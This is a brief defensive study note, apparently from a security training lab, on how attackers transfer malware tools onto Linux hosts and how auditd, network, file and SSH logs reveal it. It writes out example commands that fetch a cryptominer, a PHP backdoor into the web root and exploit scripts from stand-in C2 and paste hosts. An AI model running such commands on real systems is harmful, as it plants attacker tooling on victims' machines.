# Command & Control - Ingress Tool Transfer

## How Malware is Delivered

After Initial Access, attackers download malware using preinstalled commands:

### Transfer Methods

```bash
# Wget (most common)
wget https://github.com/xmrig/[...]/xmrig-x64.tar.gz -O /tmp/miner.tar.gz

# Curl
curl --output /var/www/html/backdoor.php "https://pastebin.thm/yTg0Ah6a"

# SSH/SCP
scp kali@c2server:/home/kali/cve-2021-4034.sh /tmp/cve-2021-4034.sh
```

## Detection

### Process Logs (Auditd)

Visible when command run on victim:
```bash
ausearch -i -x wget
ausearch -i -x curl
ausearch -i -x scp
```

### Network Traffic

Visible regardless of command execution:
- Download from known malicious IP
- Download from suspicious domain (qfpkvwgq.thm)
- Download from public service (GitHub)

### File Events

New files created:
- /tmp or /var/tmp directories
- Files named: exploit, shell.php, random string
- EDR alert on malicious binary

## Two Attack Scenarios

### Option 1: Attacker→Victim (Victim Running Download)

```bash
# On victim
ubuntu@thm-vm:~$ wget https://c2server.thm/malware.sh -O /tmp/malware.sh

# Detection
ausearch -i -x wget
# = Shows malware download on victim
```

### Option 2: Victim→Attacker (Attacker Running SCP)

```bash
# On attacker machine
attacker@attack-vm:~$ scp ./malware.sh ubuntu@thm-vm:/tmp

# Detection on victim
# New SSH login appears in /var/log/auth.log
# = Attacker connected via SSH
```

## Detection Checklist

✅ Auditd: wget/curl/nc execution  
✅ File events: New files in /tmp  
✅ Network: Connections to malicious IPs  
✅ EDR: Binary detection  
✅ Auth logs: New SSH session with file transfer  

